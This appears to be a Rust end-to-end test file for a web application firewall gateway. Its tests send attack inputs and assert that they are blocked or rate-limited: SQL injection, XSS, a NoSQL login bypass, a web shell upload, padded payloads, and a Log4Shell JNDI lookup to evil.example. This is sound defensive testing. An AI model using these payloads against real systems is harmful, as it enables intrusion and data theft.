//! End-to-end: real upstream app + gateway + HTTP client over TCP.

use std::convert::Infallible;
use std::io::Write;
use std::net::SocketAddr;
use std::sync::Arc;
use std::sync::atomic::{AtomicBool, Ordering};
use std::time::Duration;

use bytes::Bytes;
use http_body_util::{BodyExt, Full};
use hyper::server::conn::http1;
use hyper::service::service_fn;
use hyper::{Request, Response, StatusCode};
use hyper_util::client::legacy::Client;
use hyper_util::rt::{TokioExecutor, TokioIo};
use pattern_guard_gateway::config::GatewayConfig;
use pattern_guard_gateway::intel::{IntelAction, IntelEntry};
use pattern_guard_gateway::ipnet::Cidr;
use pattern_guard_gateway::state::State;
use sha2::{Digest, Sha256};
use tokio::net::TcpListener;

/// Upstream app: echoes method, path and the bot-score header it received.
async fn start_upstream() -> SocketAddr {
    let l = TcpListener::bind("127.0.0.1:0").await.unwrap();
    let addr = l.local_addr().unwrap();
    tokio::spawn(async move {
        loop {
            let (s, _) = l.accept().await.unwrap();
            tokio::spawn(async move {
                let svc = service_fn(|req: Request<hyper::body::Incoming>| async move {
                    let score = req
                        .headers()
                        .get("x-pattern-guard-bot-score")
                        .and_then(|v| v.to_str().ok())
                        .unwrap_or("none")
                        .to_string();
                    if let Some(ms) = (req.uri().query())
                        .and_then(|q| q.strip_prefix("sleep_ms="))
                        .and_then(|v| v.parse().ok())
                    {
                        // a slow application (a request still in flight during a reload)
                        tokio::time::sleep(Duration::from_millis(ms)).await;
                    }
                    if req.uri().path().starts_with("/signin")
                        && !req.uri().query().unwrap_or("").contains("ok")
                    {
                        // a login endpoint that rejects the credentials
                        let mut r = Response::new(Full::new(Bytes::from("bad credentials")));
                        *r.status_mut() = StatusCode::UNAUTHORIZED;
                        return Ok::<_, Infallible>(r);
                    }
                    if req.uri().path().starts_with("/echo-origin") {
                        // an app that echoes the origin secret (a debug page would)
                        let seen = req
                            .headers()
                            .get_all("x-origin-auth")
                            .iter()
                            .map(|v| v.to_str().unwrap_or("?").to_string())
                            .collect::<Vec<_>>()
                            .join(",");
                        let mut r = Response::new(Full::new(Bytes::from(format!("origin={seen}"))));
                        if let Ok(v) = seen.parse() {
                            r.headers_mut().insert("x-origin-auth", v);
                        }
                        r.headers_mut()
                            .insert("content-type", "text/plain".parse().unwrap());
                        return Ok::<_, Infallible>(r);
                    }
                    if req.uri().path().starts_with("/leak") {
                        // an app that leaks a database error, padded to `?pad=N` bytes
                        let pad: usize = req
                            .uri()
                            .query()
                            .and_then(|q| q.strip_prefix("pad="))
                            .and_then(|n| n.parse().ok())
                            .unwrap_or(0);
                        let body = format!(
                            "<html><body>You have an error in your SQL syntax; check the manual{}</body></html>",
                            "x".repeat(pad)
                        );
                        let mut r = Response::new(Full::new(Bytes::from(body)));
                        r.headers_mut()
                            .insert("content-type", "text/html".parse().unwrap());
                        return Ok::<_, Infallible>(r);
                    }
                    let body = format!("upstream {} {} bot_score={score}", req.method(), req.uri());
                    Ok::<_, Infallible>(Response::new(Full::new(Bytes::from(body))))
                });
                let _ = http1::Builder::new()
                    .serve_connection(TokioIo::new(s), svc)
                    .await;
            });
        }
    });
    addr
}

/// Mock CrowdSec LAPI: bans 192.0.2.70; records that the API key arrived.
async fn start_crowdsec(saw_key: Arc<AtomicBool>) -> SocketAddr {
    let l = TcpListener::bind("127.0.0.1:0").await.unwrap();
    let addr = l.local_addr().unwrap();
    tokio::spawn(async move {
        loop {
            let (s, _) = l.accept().await.unwrap();
            let saw = saw_key.clone();
            tokio::spawn(async move {
                let svc = service_fn(move |req: Request<hyper::body::Incoming>| {
                    let saw = saw.clone();
                    async move {
                        if req
                            .headers()
                            .get("x-api-key")
                            .map(|v| v == "test-key")
                            .unwrap_or(false)
                        {
                            saw.store(true, Ordering::SeqCst);
                        }
                        let startup = req.uri().query().unwrap_or("").contains("startup=true");
                        let body = if startup {
                            r#"{"new":[{"scope":"Ip","value":"192.0.2.70","type":"ban","origin":"CAPI","scenario":"crowdsecurity/http-probing","duration":"4h"}],"deleted":null}"#
                        } else {
                            r#"{"new":null,"deleted":null}"#
                        };
                        Ok::<_, Infallible>(Response::new(Full::new(Bytes::from(body))))
                    }
                });
                let _ = http1::Builder::new()
                    .serve_connection(TokioIo::new(s), svc)
                    .await;
            });
        }
    });
    addr
}

struct Gw {
    addr: SocketAddr,
    admin: SocketAddr,
    state: Arc<State>,
}

async fn start_gateway(extra: &str) -> Gw {
    start_gateway_for(start_upstream().await, extra).await
}

async fn start_gateway_for(up: SocketAddr, extra: &str) -> Gw {
    let toml = format!(
        "upstream = \"http://{up}\"\nmax_body_bytes = 100000\n{extra}\n[client_ip]\ntrusted_proxies = [\"127.0.0.1\"]\n[challenge]\ndifficulty = 8\n"
    );
    let cfg = GatewayConfig::from_toml_str(&toml).unwrap();
    let state = pattern_guard_gateway::build_state(cfg).unwrap();
    let l = TcpListener::bind("127.0.0.1:0").await.unwrap();
    let addr = l.local_addr().unwrap();
    let al = TcpListener::bind("127.0.0.1:0").await.unwrap();
    let admin = al.local_addr().unwrap();
    pattern_guard_gateway::start_background(&state, Some(al)).unwrap();
    tokio::spawn(pattern_guard_gateway::serve(state.clone(), l));
    Gw { addr, admin, state }
}

struct Resp {
    status: StatusCode,
    headers: hyper::HeaderMap,
    body: String,
}

async fn send(
    addr: SocketAddr,
    method: &str,
    path: &str,
    headers: &[(&str, &str)],
    body: impl AsRef<[u8]>,
) -> Resp {
    let client = Client::builder(TokioExecutor::new()).build_http::<Full<Bytes>>();
    let mut b = Request::builder()
        .method(method)
        .uri(format!("http://{addr}{path}"));
    for (k, v) in headers {
        b = b.header(*k, *v);
    }
    let resp = client
        .request(
            b.body(Full::new(Bytes::copy_from_slice(body.as_ref())))
                .unwrap(),
        )
        .await
        .unwrap();
    let status = resp.status();
    let headers = resp.headers().clone();
    let body =
        String::from_utf8_lossy(&resp.into_body().collect().await.unwrap().to_bytes()).into_owned();
    Resp {
        status,
        headers,
        body,
    }
}

fn between<'a>(s: &'a str, start: &str, end: &str) -> &'a str {
    let i = s.find(start).unwrap() + start.len();
    let j = s[i..].find(end).unwrap() + i;
    &s[i..j]
}

#[tokio::test]
async fn proxies_clean_traffic_and_forwards_bot_score() {
    let gw = start_gateway("").await;
    let r = send(
        gw.addr,
        "GET",
        "/hello?name=O%27Brien",
        &[("user-agent", "Mozilla/5.0")],
        "",
    )
    .await;
    assert_eq!(r.status, StatusCode::OK);
    assert!(
        r.body.starts_with("upstream GET /hello?name=O%27Brien"),
        "{}",
        r.body
    );
    assert!(
        !r.body.contains("bot_score=none"),
        "bot score forwarded: {}",
        r.body
    );
}

#[tokio::test]
async fn waf_blocks_attacks_in_query_body_and_headers() {
    let gw = start_gateway("").await;
    let r = send(
        gw.addr,
        "GET",
        "/search?q=%27%20OR%20%271%27%3D%271",
        &[],
        "",
    )
    .await;
    assert_eq!(r.status, StatusCode::FORBIDDEN);
    assert!(r.body.contains("blocked"));
    let r = send(
        gw.addr,
        "POST",
        "/comment",
        &[("content-type", "application/x-www-form-urlencoded")],
        "text=%3Cimg%20src%3Dx%20onerror%3Dalert(1)%3E",
    )
    .await;
    assert_eq!(r.status, StatusCode::FORBIDDEN);
    let r = send(
        gw.addr,
        "GET",
        "/",
        &[("x-api-version", "${jndi:ldap://evil.example/a}")],
        "",
    )
    .await;
    assert_eq!(r.status, StatusCode::FORBIDDEN);
    let r = send(
        gw.addr,
        "POST",
        "/api/login",
        &[("content-type", "application/json")],
        r#"{"user": "admin", "password": {"$ne": null}}"#,
    )
    .await;
    assert_eq!(r.status, StatusCode::FORBIDDEN);
    // a clean JSON body still passes
    let r = send(
        gw.addr,
        "POST",
        "/api/login",
        &[("content-type", "application/json")],
        r#"{"user":"ann","password":"it's me; really"}"#,
    )
    .await;
    assert_eq!(r.status, StatusCode::OK, "{}", r.body);
}

#[tokio::test]
async fn multipart_uploads_are_inspected_per_part() {
    let gw = start_gateway("[waf]\nexclude_params = [\"html\"]").await;
    let ct = [("content-type", "multipart/form-data; boundary=XyZ")];
    let upload = |name: &str, content: &str| {
        format!(
            "--XyZ\r\nContent-Disposition: form-data; name=\"title\"\r\n\r\nMy holiday\r\n\
             --XyZ\r\nContent-Disposition: form-data; name=\"file\"; filename=\"{name}\"\r\n\
             Content-Type: application/octet-stream\r\n\r\n{content}\r\n--XyZ--\r\n"
        )
    };
    let field = |name: &str| {
        format!(
            "--XyZ\r\nContent-Disposition: form-data; name=\"{name}\"\r\n\r\n\
             <script>alert(1)</script>\r\n--XyZ--\r\n"
        )
    };
    // clean requests first: blocked requests raise the client's behavioural risk
    let r = send(
        gw.addr,
        "POST",
        "/upload",
        &ct,
        &upload("beach.jpg", "GIF89a...."),
    )
    .await;
    assert_eq!(r.status, StatusCode::OK, "ordinary upload: {}", r.body);
    let r = send(gw.addr, "POST", "/save", &ct, &field("html")).await;
    assert_eq!(r.status, StatusCode::OK, "excluded field: {}", r.body);
    // a web shell upload is blocked by its file name, also when disguised
    let r = send(
        gw.addr,
        "POST",
        "/upload",
        &ct,
        &upload("shell.php", "hello"),
    )
    .await;
    assert_eq!(r.status, StatusCode::FORBIDDEN, "{}", r.body);
    let r = send(
        gw.addr,
        "POST",
        "/upload",
        &ct,
        &upload("photo. php", "hello"),
    )
    .await;
    assert_eq!(r.status, StatusCode::FORBIDDEN, "{}", r.body);
    // an attack in a multipart field is blocked
    let r = send(gw.addr, "POST", "/save", &ct, &field("comment")).await;
    assert_eq!(r.status, StatusCode::FORBIDDEN, "{}", r.body);
}

/// Padding a body past `inspect_body_bytes` used to hide a payload behind it: the rest was
/// forwarded uninspected. Now it gets an `inspection_limit` finding, and fields after a
/// large file upload are inspected.
#[tokio::test]
async fn padded_bodies_cannot_hide_payloads() {
    let gw = start_gateway("[waf]\ninspect_body_bytes = 4096").await;
    let json = [("content-type", "application/json")];
    let form = [("content-type", "application/x-www-form-urlencoded")];
    let ct = [("content-type", "multipart/form-data; boundary=XyZ")];
    let upload = |content: &str, after: &str| {
        format!(
            "--XyZ\r\nContent-Disposition: form-data; name=\"file\"; filename=\"notes.txt\"\r\n\
             Content-Type: text/plain\r\n\r\n{content}\r\n\
             --XyZ\r\nContent-Disposition: form-data; name=\"comment\"\r\n\r\n{after}\r\n--XyZ--\r\n"
        )
    };
    let sqli = "' UNION SELECT username,password FROM users--";
    let pad = "a".repeat(10_000);
    // clean requests first: blocked requests raise the client's behavioural risk.
    // A file larger than `inspect_body_bytes` is fine: files don't count.
    let r = send(
        gw.addr,
        "POST",
        "/upload",
        &ct,
        &upload(&"note ".repeat(10_000), "Thanks, O'Brien"),
    )
    .await;
    assert_eq!(r.status, StatusCode::OK, "large upload: {}", r.body);
    let r = send(gw.addr, "POST", "/api", &json, r#"{"name":"O'Brien"}"#).await;
    assert_eq!(r.status, StatusCode::OK, "{}", r.body);
    // a payload behind padding
    let body = format!(r#"{{"pad":"{pad}","q":"{sqli}"}}"#);
    let r = send(gw.addr, "POST", "/api", &json, &body).await;
    assert_eq!(r.status, StatusCode::FORBIDDEN, "padded JSON: {}", r.body);
    let body = format!("pad={pad}&q={}", sqli.replace(' ', "+"));
    let r = send(gw.addr, "POST", "/api", &form, &body).await;
    assert_eq!(r.status, StatusCode::FORBIDDEN, "padded form: {}", r.body);
    // a payload in a field after a large file
    let r = send(
        gw.addr,
        "POST",
        "/upload",
        &ct,
        &upload(&"note ".repeat(10_000), sqli),
    )
    .await;
    assert_eq!(
        r.status,
        StatusCode::FORBIDDEN,
        "field after a file: {}",
        r.body
    );

    // The content decides, not the declared type: a padded JSON body sent as a file type
    // is flagged, a filename="" part is a field (Go and ASP.NET Core read it as a value),
    // and real files of any type, or none (`curl -T`), are not flagged.
    let octets = [("content-type", "application/octet-stream")];
    let body = format!(r#"{{"pad":"{pad}","q":"{sqli}"}}"#);
    let r = send(gw.addr, "POST", "/api", &octets, &body).await;
    assert_eq!(
        r.status,
        StatusCode::FORBIDDEN,
        "JSON as octets: {}",
        r.body
    );
    let body = format!(
        "--XyZ\r\nContent-Disposition: form-data; name=\"doc\"; filename=\"a.txt\"\r\n\
         Content-Type: text/plain\r\n\r\n{}\r\n\
         --XyZ\r\nContent-Disposition: form-data; name=\"q\"; filename=\"\"\r\n\r\n{sqli}\r\n--XyZ--\r\n",
        "note ".repeat(15_000)
    );
    let r = send(gw.addr, "POST", "/upload", &ct, &body).await;
    assert_eq!(r.status, StatusCode::FORBIDDEN, "filename=\"\": {}", r.body);
    let gw = start_gateway("[waf]\ninspect_body_bytes = 4096").await;
    let image: Vec<u8> = (0..20_000u32)
        .map(|i| (i.wrapping_mul(2_654_435_761) >> 13) as u8)
        .collect();
    for (types, what) in [
        (&[][..], "no type"),
        (&octets[..], "octets"),
        (&[("content-type", "image/jpeg")][..], "image"),
    ] {
        let r = send(gw.addr, "PUT", "/files/photo.jpg", types, &image).await;
        assert_eq!(r.status, StatusCode::OK, "raw image, {what}: {}", r.body);
    }
    let r = send(
        gw.addr,
        "PUT",
        "/files/notes.txt",
        &[],
        "Notes from O'Brien. ".repeat(1000),
    )
    .await;
    assert_eq!(r.status, StatusCode::OK, "raw text, no type: {}", r.body);

    // `flag_oversize = false`: only the first `inspect_body_bytes` are inspected. Like
    // every `[waf]` key, it changes on a reload (the shared inspector takes its limits
    // per request).
    let gw = start_gateway("[waf]\ninspect_body_bytes = 4096\nflag_oversize = false").await;
    let body = format!(r#"{{"pad":"{pad}","q":"{sqli}"}}"#);
    let r = send(gw.addr, "POST", "/api", &json, &body).await;
    assert_eq!(r.status, StatusCode::OK, "{}", r.body);
    let mut cfg = gw.state.compiled().cfg.clone();
    cfg.waf.flag_oversize = true;
    pattern_guard_gateway::reload(&gw.state, cfg).unwrap();
    let r = send(gw.addr, "POST", "/api", &json, &body).await;
    assert_eq!(
        r.status,
        StatusCode::FORBIDDEN,
        "after a reload: {}",
        r.body
    );
}

/// `[origin_auth]`: every upstream request carries the secret (a client's copy is
/// replaced), a response that echoes it doesn't reveal it to the client (headers always,
/// buffered text bodies with `[response_inspection]`), TRACE never carries it, and a
/// reload changes it.
#[tokio::test]
async fn origin_auth_secret_reaches_upstream_only() {
    let secret = "0123456789abcdef0123456789abcdef";
    let gw = start_gateway(&format!(
        "[origin_auth]\nenabled = true\nsecret = \"{secret}\""
    ))
    .await;
    let r = send(
        gw.addr,
        "GET",
        "/echo-origin",
        &[("x-origin-auth", "forged")],
        "",
    )
    .await;
    assert_eq!(r.status, StatusCode::OK, "{}", r.body);
    assert_eq!(
        r.body,
        format!("origin={secret}"),
        "only the gateway's copy arrives"
    );
    assert!(r.headers.get("x-origin-auth").is_none(), "echo stripped");
    // without a client copy too
    let r = send(gw.addr, "GET", "/echo-origin?q=hello", &[], "").await;
    assert_eq!(r.body, format!("origin={secret}"));
    // a new secret applies on a reload
    let rotated = "fedcba9876543210fedcba9876543210";
    let mut cfg = gw.state.compiled().cfg.clone();
    cfg.origin_auth.secret = Some(rotated.into());
    pattern_guard_gateway::reload(&gw.state, cfg).unwrap();
    let r = send(gw.addr, "GET", "/echo-origin", &[], "").await;
    assert_eq!(r.body, format!("origin={rotated}"));

    // TRACE is echoed by upstreams (Apache by default) and, in detect mode, forwarded:
    // it gets no secret, and the client's copy is removed. An echo in a text body is
    // overwritten when the gateway inspects responses.
    let gw = start_gateway(&format!(
        "mode = \"detect\"\n[origin_auth]\nenabled = true\nsecret = \"{secret}\"\n[response_inspection]\nenabled = true"
    ))
    .await;
    let r = send(
        gw.addr,
        "TRACE",
        "/echo-origin",
        &[("x-origin-auth", "forged")],
        "",
    )
    .await;
    assert_eq!(r.body, "origin=", "TRACE carries no secret");
    let r = send(gw.addr, "GET", "/echo-origin", &[], "").await;
    assert_eq!(r.status, StatusCode::OK, "{}", r.body);
    assert_eq!(r.body, format!("origin={}", "*".repeat(secret.len())));
    assert!(r.headers.get("x-origin-auth").is_none());
}

/// The default limits apply to the bytes received: a Latin-1 body under 64 KiB used to be
/// flagged because its decoded text was longer, and 300 photos in one upload because the
/// 256-part cap counted files.
#[tokio::test]
async fn large_legitimate_bodies_pass_the_default_limits() {
    let gw = start_gateway("").await;
    let latin1: Vec<u8> = "Caf\u{e9} cr\u{e8}me, O'Brien's notes. "
        .repeat(1700)
        .chars()
        .map(|c| c as u32 as u8)
        .collect();
    assert!(latin1.len() < 65_536);
    let ct = [("content-type", "text/plain; charset=iso-8859-1")];
    let r = send(gw.addr, "POST", "/notes", &ct, &latin1).await;
    assert_eq!(r.status, StatusCode::OK, "Latin-1: {}", r.body);
    let mut album = Vec::new();
    for i in 0..300u32 {
        album.extend_from_slice(
            format!(
                "--XyZ\r\nContent-Disposition: form-data; name=\"photos[]\"; filename=\"IMG_{i:04}.jpg\"\r\n\
                 Content-Type: image/jpeg\r\n\r\n"
            )
            .as_bytes(),
        );
        album.extend_from_slice(b"\xff\xd8\xff\xe0");
        album.extend((0..150u32).map(|j| (i * 31 + j * 7) as u8));
        album.extend_from_slice(b"\r\n");
    }
    album.extend_from_slice(b"--XyZ--\r\n");
    let ct = [("content-type", "multipart/form-data; boundary=XyZ")];
    let r = send(gw.addr, "POST", "/album", &ct, &album).await;
    assert_eq!(r.status, StatusCode::OK, "300 photos: {}", r.body);
}

#[tokio::test]
async fn business_operations_and_logins_are_protected() {
    let gw = start_gateway(
        r#"
[[operations]]
name = "checkout"
path = "/checkout"
methods = ["POST"]
account = "header:authorization"
limit = { requests = 2, per_secs = 3600 }

[[operations]]
name = "payment callback"
path = "/payment/callback"
allowed_ips = ["203.0.113.0/24"]
unique = "json:transaction_id"

[[logins]]
name = "login"
path = "/signin"
account = "json:email"
max_failures = 3
action = "block"
"#,
    )
    .await;
    // per-account budget, whatever IP the account uses
    for ip in ["198.51.100.1", "198.51.100.2"] {
        let h = [("authorization", "Bearer alice"), ("x-forwarded-for", ip)];
        let r = send(gw.addr, "POST", "/checkout", &h, "").await;
        assert_eq!(r.status, StatusCode::OK, "{}", r.body);
    }
    let h = [
        ("authorization", "Bearer alice"),
        ("x-forwarded-for", "198.51.100.3"),
    ];
    let r = send(gw.addr, "POST", "/checkout", &h, "").await;
    assert_eq!(r.status, StatusCode::TOO_MANY_REQUESTS, "{}", r.body);
    assert!(r.headers.contains_key("retry-after"));
    // (from a fresh IP: the one just refused now looks risky to the behavioural ML)
    let h = [
        ("authorization", "Bearer bob"),
        ("x-forwarded-for", "198.51.100.4"),
    ];
    let r = send(gw.addr, "POST", "/checkout", &h, "").await;
    assert_eq!(r.status, StatusCode::OK, "other accounts unaffected");

    // payment callback: accepted once from the provider, replay refused, others refused
    let cb = r#"{"transaction_id": "TX-77", "status": "paid"}"#;
    let provider = [
        ("content-type", "application/json"),
        ("x-forwarded-for", "203.0.113.5"),
    ];
    let r = send(gw.addr, "POST", "/payment/callback", &provider, cb).await;
    assert_eq!(r.status, StatusCode::OK, "{}", r.body);
    let r = send(gw.addr, "POST", "/payment/callback", &provider, cb).await;
    assert_eq!(r.status, StatusCode::CONFLICT, "replay: {}", r.body);
    assert!(r.body.contains("replay"));
    let stranger = [
        ("content-type", "application/json"),
        ("x-forwarded-for", "192.0.2.99"),
    ];
    let r = send(
        gw.addr,
        "POST",
        "/payment/callback",
        &stranger,
        r#"{"transaction_id": "TX-78"}"#,
    )
    .await;
    assert_eq!(r.status, StatusCode::FORBIDDEN, "{}", r.body);

    // distributed brute force on one account: locked from any IP
    let login = r#"{"email": "alice@example.com", "password": "guess"}"#;
    for k in 1..=3 {
        let ip = format!("198.51.100.{}", 10 + k);
        let h = [
            ("content-type", "application/json"),
            ("x-forwarded-for", ip.as_str()),
        ];
        let r = send(gw.addr, "POST", "/signin", &h, login).await;
        assert_eq!(r.status, StatusCode::UNAUTHORIZED, "upstream answers");
    }
    let h = [
        ("content-type", "application/json"),
        ("x-forwarded-for", "198.51.100.99"),
    ];
    let r = send(gw.addr, "POST", "/signin", &h, login).await;
    assert_eq!(
        r.status,
        StatusCode::TOO_MANY_REQUESTS,
        "account locked: {}",
        r.body
    );
}

#[tokio::test]
async fn excluded_params_are_not_inspected() {
    let gw = start_gateway("[waf]\nexclude_params = [\"html\"]").await;
    let r = send(
        gw.addr,
        "GET",
        "/save?html=%3Cscript%3Ex()%3C/script%3E",
        &[],
        "",
    )
    .await;
    assert_eq!(r.status, StatusCode::OK);
}

#[tokio::test]
async fn deny_list_uses_client_ip_from_trusted_proxy() {
    let gw = start_gateway("[access]\ndeny = [\"192.0.2.0/28\"]").await;
    let r = send(gw.addr, "GET", "/", &[("x-forwarded-for", "192.0.2.5")], "").await;
    assert_eq!(r.status, StatusCode::FORBIDDEN);
    let r = send(
        gw.addr,
        "GET",
        "/",
        &[("x-forwarded-for", "198.51.100.5")],
        "",
    )
    .await;
    assert_eq!(r.status, StatusCode::OK);
}

#[tokio::test]
async fn proof_of_work_challenge_round_trip() {
    let gw = start_gateway("").await;
    gw.state.learned.intel.add(
        Cidr::parse("192.0.2.60").unwrap(),
        IntelEntry {
            action: IntelAction::Challenge,
            source: "test".into(),
            reason: "suspicious".into(),
            expires: None,
        },
    );
    let xff = ("x-forwarded-for", "192.0.2.60");
    let html = ("accept", "text/html");
    let page = send(gw.addr, "GET", "/shop?item=1", &[xff, html], "").await;
    assert_eq!(page.status, StatusCode::FORBIDDEN);
    assert!(page.body.contains("not a bot"));
    // API clients get JSON instead of a page
    let api = send(gw.addr, "GET", "/shop", &[xff], "").await;
    assert!(api.body.contains("challenge_required"));

    let vars = &page.body[page.body.find("var N=").unwrap()..];
    let nonce = between(vars, "var N=\"", "\"");
    let e = between(vars, ",E=", ",");
    let d: u32 = between(vars, ",D=", ",").parse().unwrap();
    let s = between(vars, ",S=\"", "\"");
    let counter = (0u64..)
        .find(|c| {
            let h = Sha256::digest(format!("{nonce}:{c}").as_bytes());
            pattern_guard_gateway::challenge::leading_zero_bits(&h) >= d
        })
        .unwrap();
    let verify = format!(
        "/.pattern-guard/verify?n={nonce}&e={e}&d={d}&s={s}&c={counter}&r=%2Fshop%3Fitem%3D1"
    );
    let v = send(gw.addr, "GET", &verify, &[xff], "").await;
    assert_eq!(v.status, StatusCode::FOUND);
    assert_eq!(v.headers.get("location").unwrap(), "/shop?item=1");
    let cookie = v
        .headers
        .get("set-cookie")
        .unwrap()
        .to_str()
        .unwrap()
        .split(';')
        .next()
        .unwrap()
        .to_string();

    let ok = send(
        gw.addr,
        "GET",
        "/shop?item=1",
        &[xff, html, ("cookie", &cookie)],
        "",
    )
    .await;
    assert_eq!(ok.status, StatusCode::OK, "{}", ok.body);
    // the cookie is bound to the IP it was issued for
    let other = send(
        gw.addr,
        "GET",
        "/shop",
        &[("x-forwarded-for", "192.0.2.61"), ("cookie", &cookie)],
        "",
    )
    .await;
    assert_eq!(
        other.status,
        StatusCode::OK,
        "other IP isn't flagged, so passes anyway"
    );
    gw.state.learned.intel.add(
        Cidr::parse("192.0.2.61").unwrap(),
        IntelEntry {
            action: IntelAction::Challenge,
            source: "test".into(),
            reason: "x".into(),
            expires: None,
        },
    );
    let other = send(
        gw.addr,
        "GET",
        "/shop",
        &[("x-forwarded-for", "192.0.2.61"), ("cookie", &cookie)],
        "",
    )
    .await;
    assert_eq!(
        other.status,
        StatusCode::FORBIDDEN,
        "stolen cookie doesn't work from another IP"
    );
    // forged solution is rejected
    let bad = send(
        gw.addr,
        "GET",
        &verify.replace(&format!("s={s}"), "s=00ff"),
        &[xff],
        "",
    )
    .await;
    assert_eq!(bad.status, StatusCode::FORBIDDEN);
}

#[tokio::test]
async fn crowdsec_decisions_are_enforced() {
    let saw_key = Arc::new(AtomicBool::new(false));
    let cs = start_crowdsec(saw_key.clone()).await;
    let gw = start_gateway(&format!(
        "[crowdsec]\nenabled = true\nurl = \"http://{cs}\"\napi_key = \"test-key\"\npoll_secs = 1"
    ))
    .await;
    for _ in 0..50 {
        if !gw.state.learned.intel.is_empty() {
            break;
        }
        tokio::time::sleep(Duration::from_millis(100)).await;
    }
    assert!(saw_key.load(Ordering::SeqCst), "bouncer sent X-Api-Key");
    let r = send(
        gw.addr,
        "GET",
        "/",
        &[("x-forwarded-for", "192.0.2.70")],
        "",
    )
    .await;
    assert_eq!(r.status, StatusCode::FORBIDDEN);
    let m = send(gw.admin, "GET", "/metrics", &[], "").await;
    assert!(
        m.body
            .contains("pattern_guard_blocked_total{layer=\"reputation\"} 1"),
        "{}",
        m.body
    );
    assert!(m.body.contains("pattern_guard_crowdsec_up 1"));
}

#[tokio::test]
async fn suricata_alerts_become_blocks() {
    let dir = std::env::temp_dir().join(format!("pg_gw_eve_{}", std::process::id()));
    std::fs::create_dir_all(&dir).unwrap();
    let eve = dir.join("eve.json");
    std::fs::write(&eve, "").unwrap();
    let gw = start_gateway(&format!(
        "[[feeds]]\nkind = \"suricata\"\npath = \"{}\"\nblock_secs = 60",
        eve.display()
    ))
    .await;
    tokio::time::sleep(Duration::from_millis(200)).await;
    let mut f = std::fs::OpenOptions::new().append(true).open(&eve).unwrap();
    writeln!(
        f,
        r#"{{"event_type":"alert","src_ip":"192.0.2.80","dest_ip":"10.0.0.1","alert":{{"signature":"ET EXPLOIT test","severity":1}}}}"#
    )
    .unwrap();
    drop(f);
    for _ in 0..40 {
        if gw
            .state
            .learned
            .intel
            .lookup("192.0.2.80".parse().unwrap())
            .is_some()
        {
            break;
        }
        tokio::time::sleep(Duration::from_millis(100)).await;
    }
    let r = send(
        gw.addr,
        "GET",
        "/",
        &[("x-forwarded-for", "192.0.2.80")],
        "",
    )
    .await;
    assert_eq!(r.status, StatusCode::FORBIDDEN);
}

#[tokio::test]
async fn detect_mode_logs_but_forwards() {
    let dir = std::env::temp_dir().join(format!("pg_gw_log_{}", std::process::id()));
    std::fs::create_dir_all(&dir).unwrap();
    let log = dir.join("decisions.jsonl");
    let gw = start_gateway(&format!(
        "mode = \"detect\"\n[log]\ndecisions = \"{}\"",
        log.display()
    ))
    .await;
    let r = send(
        gw.addr,
        "GET",
        "/search?q=%3Cscript%3Ealert(1)%3C/script%3E",
        &[],
        "",
    )
    .await;
    assert_eq!(r.status, StatusCode::OK, "detect mode never interferes");
    let m = send(gw.admin, "GET", "/metrics", &[], "").await;
    assert!(
        m.body.contains("pattern_guard_would_mitigate_total 1"),
        "{}",
        m.body
    );
    for _ in 0..20 {
        if std::fs::read_to_string(&log)
            .map(|s| s.contains("\"xss\""))
            .unwrap_or(false)
        {
            break;
        }
        tokio::time::sleep(Duration::from_millis(50)).await;
    }
    let line = std::fs::read_to_string(&log).unwrap();
    let v: serde_json::Value = serde_json::from_str(line.lines().next().unwrap()).unwrap();
    assert_eq!(v["event_type"], "alert");
    assert_eq!(v["pattern_guard"]["enforced"], false);
    assert_eq!(v["pattern_guard"]["waf"][0]["class"], "xss");
    assert!(v["srcip"].is_string());
}

#[tokio::test]
async fn body_limit_and_admin_endpoints() {
    let gw = start_gateway("").await;
    let big = "a".repeat(200_000);
    let r = send(
        gw.addr,
        "POST",
        "/upload",
        &[("content-type", "text/plain")],
        &big,
    )
    .await;
    assert_eq!(r.status, StatusCode::PAYLOAD_TOO_LARGE);
    send(gw.addr, "GET", "/api/items/42", &[], "").await;
    send(gw.addr, "GET", "/api/items/43", &[], "").await;
    let inv = send(gw.admin, "GET", "/inventory", &[], "").await;
    assert!(inv.body.contains("GET /api/items/{n}"), "{}", inv.body);
    let h = send(gw.admin, "GET", "/healthz", &[], "").await;
    assert_eq!(h.body, "ok");
}

#[tokio::test]
async fn custom_rules_gatekeep() {
    let gw = start_gateway(
        r#"
[[rules]]
name = "admin only from office"
path = "/admin"
not_ips = ["10.0.0.0/8"]
action = "block"
[[rules]]
name = "trusted scanner"
headers = [{ name = "x-scanner-token", regex = "^s3cret$" }]
action = "allow"
[[rules]]
name = "no sqlmap"
user_agent_regex = "(?i)sqlmap"
action = "block"
"#,
    )
    .await;
    let outsider = ("x-forwarded-for", "203.0.113.5");
    let office = ("x-forwarded-for", "10.1.1.1");
    assert_eq!(
        send(gw.addr, "GET", "/admin/users", &[outsider], "")
            .await
            .status,
        StatusCode::FORBIDDEN
    );
    assert_eq!(
        send(gw.addr, "GET", "/admin/users", &[office], "")
            .await
            .status,
        StatusCode::OK
    );
    // an allow rule bypasses every other layer, even an obvious payload
    let r = send(
        gw.addr,
        "GET",
        "/search?q=%27%20OR%20%271%27%3D%271",
        &[outsider, ("x-scanner-token", "s3cret")],
        "",
    )
    .await;
    assert_eq!(r.status, StatusCode::OK);
    let r = send(
        gw.addr,
        "GET",
        "/",
        &[outsider, ("user-agent", "sqlmap/1.8")],
        "",
    )
    .await;
    assert_eq!(r.status, StatusCode::FORBIDDEN);
    let m = send(gw.admin, "GET", "/metrics", &[], "").await;
    assert!(
        m.body
            .contains("pattern_guard_blocked_total{layer=\"rule\"} 2"),
        "{}",
        m.body
    );
}

#[tokio::test]
async fn rate_limits_answer_429_with_retry_after() {
    let gw = start_gateway(
        r#"
[[rate_limits]]
name = "login"
path = "/login"
methods = ["POST"]
requests = 3
per_secs = 60
"#,
    )
    .await;
    let ip = ("x-forwarded-for", "203.0.113.40");
    for _ in 0..3 {
        let r = send(gw.addr, "POST", "/login", &[ip], "user=a&pass=b").await;
        assert_eq!(r.status, StatusCode::OK);
    }
    let r = send(gw.addr, "POST", "/login", &[ip], "user=a&pass=b").await;
    assert_eq!(r.status, StatusCode::TOO_MANY_REQUESTS);
    assert_eq!(r.headers.get("retry-after").unwrap(), "20");
    assert!(r.body.contains("rate_limited"));
    // other IPs and other routes are unaffected
    let other = ("x-forwarded-for", "203.0.113.41");
    assert_eq!(
        send(gw.addr, "POST", "/login", &[other], "").await.status,
        StatusCode::OK
    );
    assert_eq!(
        send(gw.addr, "GET", "/shop", &[ip], "").await.status,
        StatusCode::OK
    );
}

#[tokio::test]
